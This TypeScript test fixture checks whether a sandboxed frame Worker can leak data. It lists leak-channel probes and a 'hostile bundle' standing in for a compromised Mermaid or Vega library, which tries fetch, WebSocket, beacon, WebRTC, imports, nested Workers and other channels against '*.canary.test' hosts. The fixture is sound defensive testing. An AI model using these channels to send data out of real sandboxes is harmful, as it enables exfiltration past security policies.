/** A leak probe: one try of one leak channel (security §2.1) from the Worker of a frame. */
interface LeakProbe {
  /** The leak channel id comes first, such as `lc1` for LC1. The name is also the canary name. */
  name: string;
  /** True when the control run, with no frame CSP, must show the probe's canary name. */
  network: boolean;
}

export const LEAK_PROBES: LeakProbe[] = [
  { name: "lc1-fetch", network: true },
  { name: "lc1-xhr", network: true },
  { name: "lc1-websocket", network: true },
  { name: "lc1-eventsource", network: true },
  { name: "lc1-webtransport", network: true },
  { name: "lc1-beacon", network: false },
  { name: "lc2-webrtc", network: false },
  { name: "lc3-navigate", network: false },
  { name: "lc4-open", network: false },
  { name: "lc5-prefetch", network: false },
  { name: "lc6-dns-prefetch", network: false },
  { name: "lc7-css", network: false },
  { name: "lc8-media", network: false },
  { name: "lc9-font", network: true },
  { name: "lc10-import-scripts", network: true },
  { name: "lc10-import", network: true },
  { name: "lc10-url-worker", network: false },
  { name: "lc11-nested-worker", network: true },
  { name: "lc12-ping", network: false },
  { name: "lc13-report", network: false },
  { name: "lc14-storage", network: false },
  { name: "lc14-broadcast", network: false },
  { name: "lc15-device", network: false },
  { name: "lc16-shared-memory", network: false },
  { name: "lc16-busy-loop", network: false },
];

/**
 * Hostile frame bundle: test code in place of a compromised Mermaid or Vega.
 * On a request, it runs each probe and replies with one outcome for each: sent, blocked or absent.
 */
export const HOSTILE_BUNDLE: string = String.raw`
const canary = (name) => "https://" + name + ".canary.test/x";
const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const settle = (promise) => Promise.race([promise.then(() => "sent", () => "blocked"), wait(1500).then(() => "sent")]);
const attempt = async (run) => {
  try { return await run(); } catch { return "blocked"; }
};
const absentUnless = (present, run) => (present ? attempt(run) : Promise.resolve("absent"));
const probes = {
  "lc1-fetch": () => settle(fetch(canary("lc1-fetch"))),
  "lc1-xhr": () => attempt(() => { const request = new XMLHttpRequest(); request.open("GET", canary("lc1-xhr")); request.send(); return "sent"; }),
  "lc1-websocket": () => attempt(() => { new WebSocket("wss://lc1-websocket.canary.test/x"); return "sent"; }),
  "lc1-eventsource": () => absentUnless(typeof EventSource === "function", () => { new EventSource(canary("lc1-eventsource")); return "sent"; }),
  "lc1-webtransport": () => absentUnless(typeof WebTransport === "function", () => settle(new WebTransport(canary("lc1-webtransport")).ready)),
  "lc1-beacon": () => absentUnless(typeof navigator.sendBeacon === "function", () => (navigator.sendBeacon(canary("lc1-beacon"), "x") ? "sent" : "blocked")),
  "lc2-webrtc": () => absentUnless(typeof RTCPeerConnection === "function", () => { const peer = new RTCPeerConnection({ iceServers: [{ urls: "stun:lc2-webrtc.canary.test:3478" }] }); peer.createDataChannel("x"); return peer.createOffer().then((offer) => peer.setLocalDescription(offer)).then(() => "sent"); }),
  "lc3-navigate": () => absentUnless(typeof document === "object", () => { location.href = canary("lc3-navigate"); return "sent"; }),
  "lc4-open": () => absentUnless(typeof open === "function", () => (open(canary("lc4-open")) ? "sent" : "blocked")),
  "lc5-prefetch": () => absentUnless(typeof document === "object", () => "sent"),
  "lc6-dns-prefetch": () => absentUnless(typeof document === "object", () => "sent"),
  "lc7-css": () => absentUnless(typeof document === "object", () => "sent"),
  "lc8-media": () => absentUnless(typeof Image === "function", () => "sent"),
  "lc9-font": () => absentUnless(typeof FontFace === "function", () => { const face = new FontFace("x", "url(" + canary("lc9-font") + ")"); self.fonts?.add(face); return settle(face.load()); }),
  "lc10-import-scripts": () => attempt(() => { importScripts(canary("lc10-import-scripts")); return "sent"; }),
  "lc10-import": () => settle(import(canary("lc10-import"))),
  "lc10-url-worker": () => attempt(() => { new Worker(canary("lc10-url-worker")); return "sent"; }),
  "lc11-nested-worker": () => attempt(() => {
    const source = "fetch('" + canary("lc11-nested-worker") + "').catch(() => {})";
    new Worker(URL.createObjectURL(new Blob([source], { type: "text/javascript" })));
    return wait(500).then(() => "sent");
  }),
  "lc12-ping": () => absentUnless(typeof document === "object", () => "sent"),
  "lc13-report": () => absentUnless(typeof ReportingObserver === "function", () => "sent"),
  "lc14-storage": () => attempt(async () => {
    const results = [];
    for (const run of [() => indexedDB.open("x"), () => caches.open("x")]) {
      try { await run(); results.push("sent"); } catch { results.push("blocked"); }
    }
    return results.includes("sent") ? "sent" : "blocked";
  }),
  "lc14-broadcast": () => absentUnless(typeof BroadcastChannel === "function", () => { new BroadcastChannel("tavola-canary").postMessage("leak"); return "sent"; }),
  "lc15-device": () => absentUnless(typeof Notification === "function" && typeof Notification.requestPermission === "function", () => settle(Notification.requestPermission())),
  "lc16-shared-memory": () => Promise.resolve(typeof SharedArrayBuffer === "function" ? "sent" : "absent"),
  "lc16-busy-loop": () => { const start = performance.now(); while (performance.now() - start < 1000) {} return Promise.resolve("sent"); },
};
onmessage = async (event) => {
  const outcomes = {};
  for (const [name, run] of Object.entries(probes)) outcomes[name] = await run();
  await wait(1500);
  postMessage({ id: event.data.id, reply: outcomes });
};
`;

/** Frame bundle for S-002: it echoes each request after a delay, and says that it runs in a Worker. */
export const ECHO_BUNDLE: string = String.raw`
onmessage = (event) => {
  setTimeout(() => postMessage({ id: event.data.id, reply: { echo: event.data.request, worker: typeof WorkerGlobalScope === "function" } }), 300);
};
`;
